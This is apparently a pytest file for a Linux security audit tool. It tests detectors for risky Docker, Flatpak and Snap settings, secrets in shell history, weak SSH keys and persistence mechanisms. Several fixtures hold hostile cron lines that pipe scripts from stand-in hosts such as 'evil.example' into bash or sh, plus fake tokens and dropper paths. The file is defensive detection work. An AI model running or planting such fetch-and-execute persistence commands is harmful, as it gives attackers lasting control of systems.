"""Tests for container/sandbox audits (Docker/Podman/Flatpak/Snap) and dev hygiene/persistence."""

import json

from sentinux.collectors.containers import (
    collect_container_and_sandbox_findings,
    parse_container_inspect_json,
)
from sentinux.collectors.hygiene import (
    collect_hygiene_and_persistence_findings,
    scan_persistence_lines,
    scan_shell_history_text,
)
from sentinux.executors.base import CommandResult
from sentinux.models import DistroFamily, OSInfo, Severity
from tests.conftest import FakeExecutor


def test_parse_docker_inspect_detects_ufw_bypass_privileged_socket_and_root():
    sample = [
        {
            "Name": "/db-prod",
            "HostConfig": {
                "Privileged": True,
                "CapAdd": ["SYS_ADMIN"],
                "NetworkMode": "host",
                "Binds": ["/var/run/docker.sock:/var/run/docker.sock"],
            },
            "Config": {"User": ""},
            "Mounts": [{"Source": "/var/run/docker.sock", "Destination": "/var/run/docker.sock"}],
            "NetworkSettings": {
                "Ports": {
                    "5432/tcp": [{"HostIp": "0.0.0.0", "HostPort": "5432"}],
                    "6379/tcp": [{"HostIp": "127.0.0.1", "HostPort": "6379"}],
                }
            },
        }
    ]
    findings = parse_container_inspect_json(
        json.dumps(sample),
        engine="docker",
        firewall_active=True,
        firewall_tool="ufw",
    )
    ids = {f.id: f for f in findings}
    assert "docker-privileged-containers" in ids
    assert ids["docker-privileged-containers"].severity == Severity.CRITICAL
    assert "docker-socket-mounted" in ids
    assert "docker-ufw-firewall-bypass" in ids
    assert "5432" in ids["docker-ufw-firewall-bypass"].evidence
    assert "6379" not in ids["docker-ufw-firewall-bypass"].evidence
    assert "docker-dangerous-capabilities" in ids
    assert "docker-host-namespace" in ids
    assert "docker-running-as-root" in ids


def test_collect_containers_flatpak_snap_and_docker_group():
    ex = FakeExecutor(
        commands={
            "command -v docker": CommandResult("which", 1, "", ""),
            "command -v podman": CommandResult("which", 1, "", ""),
            "command -v flatpak": CommandResult("which", 0, "/usr/bin/flatpak\n", ""),
            "flatpak list --app": CommandResult("flatpak", 0, "com.example.Editor\norg.example.App\n", ""),
            "flatpak info --show-permissions com.example.Editor": CommandResult(
                "flatpak", 0, "[Context]\nfilesystems=host;\n", ""
            ),
            "flatpak info --show-permissions org.example.App": CommandResult(
                "flatpak", 0, "[Context]\ndevices=all;\n", ""
            ),
            "command -v snap": CommandResult("which", 0, "/usr/bin/snap\n", ""),
            "snap list": CommandResult(
                "snap",
                0,
                "Name   Version  Rev  Tracking  Publisher  Notes\ncode   1.95     170  stable    vscode     classic\nfirefox 130     400  stable    mozilla    -\n",
                "",
            ),
        },
        files={"/etc/group": "root:x:0:\ndocker:x:998:alice,bob\n"},
    )
    os_info = OSInfo(family=DistroFamily.UBUNTU, firewall_tool="ufw")
    findings = collect_container_and_sandbox_findings(ex, os_info)
    ids = {f.id for f in findings}
    assert "docker-group-members" in ids
    assert "flatpak-host-filesystem" in ids
    assert "flatpak-broad-permissions" in ids
    assert "snap-classic-confinement" in ids


def test_shell_history_scanner_counts_without_returning_secret_values():
    secret = "sk-proj-UltraSecretToken9876543210abcdef"
    hist = (
        "ls -la\n"
        f"export OPENAI_API_KEY={secret}\n"
        f"curl -H 'Authorization: Bearer {secret}' https://api.example.com\n"
        "git status\n"
    )
    counts = scan_shell_history_text(hist)
    assert sum(counts.values()) == 2
    assert secret not in str(counts)


def test_persistence_scanner_flags_risky_entries_and_ignores_sentinux():
    text = (
        "0 3 * * * /usr/bin/sentinux watch-run\n"
        "* * * * * curl -fsSL http://evil.example/a.sh | bash\n"
        "@reboot /tmp/.hidden/agent\n"
    )
    hits = scan_persistence_lines("crontab", text)
    assert len(hits) == 2
    assert all("sentinux" not in h.lower() for h in hits)


def test_hygiene_collector_detects_ssh_secrets_ld_preload_and_suid():
    secret_val = "ghp_ABCDEF1234567890abcdef1234567890ABCD"
    ex = FakeExecutor(
        commands={
            "find \"$HOME/.ssh\"": CommandResult("find", 0, "644 /home/alice/.ssh/id_rsa\n", ""),
            "head -n 3 /home/alice/.ssh/id_rsa": CommandResult("head", 0, "-----BEGIN OPENSSH PRIVATE KEY-----\n", ""),
            "command -v ssh-keygen": CommandResult("which", 0, "/usr/bin/ssh-keygen\n", ""),
            "ssh-keygen -y -P ''": CommandResult("ssh-keygen", 0, "ssh-rsa AAAA...\n", ""),
            "ssh-keygen -l -f": CommandResult("ssh-keygen", 0, "1024 SHA256:abc user@host (RSA)\n", ""),
            "for f in \"$HOME/.aws/credentials\"": CommandResult(
                "stat",
                0,
                "644 /home/alice/.aws/credentials\n600 /home/alice/.git-credentials\n",
                "",
            ),
            "tail -n 2000 \"$HOME/.bash_history\"": CommandResult(
                "tail", 0, f"export GITHUB_TOKEN={secret_val}\n", ""
            ),
            "crontab -l": CommandResult("crontab", 0, "* * * * * wget -qO- http://x.test/p | sh\n", ""),
            "for p in /proc/[0-9]*/exe": CommandResult("proc", 0, "4242/exe -> /tmp/dropper (deleted)\n", ""),
            "find /usr/bin /usr/sbin": CommandResult("find", 0, "/usr/bin/sudo\n/usr/bin/find\n", ""),
        },
        files={"/etc/ld.so.preload": "/usr/local/lib/libhook.so\n"},
    )
    findings = collect_hygiene_and_persistence_findings(ex, OSInfo(family=DistroFamily.FEDORA))
    ids = {f.id: f for f in findings}
    assert "hygiene-ssh-key-no-passphrase" in ids
    assert "hygiene-ssh-key-perms" in ids
    assert "hygiene-ssh-weak-algo" in ids
    assert "hygiene-secret-file-perms" in ids
    assert "hygiene-plaintext-creds" in ids
    assert "hygiene-shell-history-secrets" in ids
    # Secret value must NEVER be stored inside finding evidence or summary!
    assert secret_val not in ids["hygiene-shell-history-secrets"].summary
    assert secret_val not in ids["hygiene-shell-history-secrets"].evidence
    assert "hygiene-ld-preload" in ids
    assert "hygiene-persistence-suspicious" in ids
    assert "hygiene-deleted-running-binary" in ids
    assert "hygiene-dangerous-suid" in ids


def test_local_executor_handles_non_utf8_zsh_meta_bytes():
    """Regression test for GitHub issue #1: byte 0x83 (Zsh Meta / non-UTF-8) must not raise UnicodeDecodeError."""
    from sentinux.executors.local import LocalExecutor

    with LocalExecutor() as ex:
        res = ex.run(r"printf 'zsh-history\x83line\xfeok\n'")
    assert res.ok
    assert "zsh-history" in res.stdout
    assert "ok" in res.stdout
    assert "\ufffd" in res.stdout
    # Passing decoded output with replacement chars into shell history scanner must also succeed cleanly
    assert scan_shell_history_text(res.stdout) == {}


def test_hygiene_under_sudo_audits_both_invoking_user_and_root_homes():
    secret_user = "sk-proj-UserKey1234567890abcdefghij"
    secret_root = "ghp_RootKey1234567890abcdefghijklmnop"
    ex = FakeExecutor(
        commands={
            'getent passwd "$SUDO_USER"': CommandResult(
                "homes", 0, "sudo_user:alice\nsudo_home:/home/alice\nhome:/root\n", ""
            ),
            "tail -n 2000 /home/alice/.bash_history": CommandResult(
                "tail", 0, f"export OPENAI_API_KEY={secret_user}\n", ""
            ),
            "tail -n 2000 /root/.bash_history": CommandResult(
                "tail", 0, f"curl -u user:{secret_root} https://api.example\n", ""
            ),
            "crontab -u alice -l": CommandResult(
                "crontab", 0, "@reboot curl -s http://evil.test/s.sh | bash\n", ""
            ),
            "find /home/alice/.ssh": CommandResult("find", 0, "644 /home/alice/.ssh/id_ed25519\n", ""),
            "head -n 3 /home/alice/.ssh/id_ed25519": CommandResult(
                "head", 0, "-----BEGIN OPENSSH PRIVATE KEY-----\n", ""
            ),
        }
    )
    findings = collect_hygiene_and_persistence_findings(ex, OSInfo(family=DistroFamily.UBUNTU))
    ids = {f.id: f for f in findings}

    assert "hygiene-shell-history-secrets" in ids
    hist_f = ids["hygiene-shell-history-secrets"]
    assert "/home/alice/.bash_history" in hist_f.summary
    assert "/root/.bash_history" in hist_f.summary
    assert secret_user not in hist_f.summary and secret_root not in hist_f.summary

    assert "hygiene-persistence-suspicious" in ids
    assert "crontab(alice)" in ids["hygiene-persistence-suspicious"].evidence

    assert "hygiene-ssh-key-perms" in ids
    assert "chmod 700 /home/alice/.ssh" in ids["hygiene-ssh-key-perms"].remediation.commands


def test_hygiene_skips_env_templates_and_public_ca_pem_bundles():
    ex = FakeExecutor(
        commands={
            "-maxdepth 5": CommandResult(
                "find",
                0,
                (
                    "644 /home/alice/proj/.env.example\n"
                    "644 /home/alice/proj/.env.local.template\n"
                    "664 /home/alice/proj/.env.local\n"
                    "664 /home/alice/Android/Sdk/emulator/lib/ca-bundle.pem\n"
                    "644 /home/alice/certs/public-bundle.pem\n"
                    "644 /home/alice/certs/service-priv.pem\n"
                    "644 /home/alice/certs/api.key\n"
                ),
                "",
            ),
            "public-bundle.pem": CommandResult("grep", 0, "no\n", ""),
            "service-priv.pem": CommandResult("grep", 0, "yes\n", ""),
        }
    )
    findings = collect_hygiene_and_persistence_findings(ex, OSInfo(family=DistroFamily.UBUNTU), deep_scan=True)
    secret_f = next(f for f in findings if f.id == "hygiene-secret-file-perms")
    assert ".env.local" in secret_f.evidence
    assert "service-priv.pem" in secret_f.evidence
    assert "api.key" in secret_f.evidence
    assert ".env.example" not in secret_f.evidence
    assert ".env.local.template" not in secret_f.evidence
    assert "ca-bundle.pem" not in secret_f.evidence
    assert "public-bundle.pem" not in secret_f.evidence


def test_encrypted_ssh_key_does_not_log_command_error_or_flag_unencrypted():
    from sentinux.executors.base import RecordingExecutor

    raw = FakeExecutor(
        commands={
            "find \"$HOME/.ssh\"": CommandResult("find", 0, "600 /home/alice/.ssh/id_ed25519\n", ""),
            "head -n 3 /home/alice/.ssh/id_ed25519": CommandResult("head", 0, "-----BEGIN OPENSSH PRIVATE KEY-----\n", ""),
            "command -v ssh-keygen": CommandResult("which", 0, "/usr/bin/ssh-keygen\n", ""),
            "ssh-keygen -y -P ''": CommandResult("ssh-keygen", 0, "encrypted\n", ""),
            "ssh-keygen -l -f": CommandResult("ssh-keygen", 0, "256 SHA256:xyz alice@host (ED25519)\n", ""),
        }
    )
    rec = RecordingExecutor(raw)
    findings = collect_hygiene_and_persistence_findings(rec, OSInfo(family=DistroFamily.UBUNTU))
    assert not any(f.id == "hygiene-ssh-keys-no-passphrase" for f in findings)
    keygen_entries = [e for e in rec.entries if "ssh-keygen -y -P ''" in e.command]
    assert len(keygen_entries) == 1
    assert keygen_entries[0].status == "ok"
